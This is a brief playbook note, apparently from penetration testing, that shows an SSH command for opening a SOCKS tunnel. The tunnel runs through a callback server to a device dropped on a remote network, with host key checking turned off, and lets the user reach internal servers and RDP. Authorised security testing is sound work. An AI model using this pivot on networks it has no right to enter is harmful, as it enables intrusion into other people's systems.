# Tunnel all Traffic over Server to dropped device
This will allow you to tunnel anything on the remote network. This would be useful if you want to RDP to servers on the remote site or access web resources.
```sh
ssh -D <LOCAL_PROXY_PORT> -oProxyCommand="ssh -W %h:%p <CALLBACK_USER>@<CALLBACK_IP> -p<CALLBACK_PORT>" -oStricthostKeyChecking=no <DROP_USER>@127.0.0.1 -p<DROP_PORT_ON_CALLOUT SERVER>
```
An example would be:
```sh
ssh -D 8765 -oProxyCommand="ssh -W %h:%p user@1.2.3.4 -p22" -oStricthostKeyChecking=no sshuser_001@127.0.0.1 -p34567
```
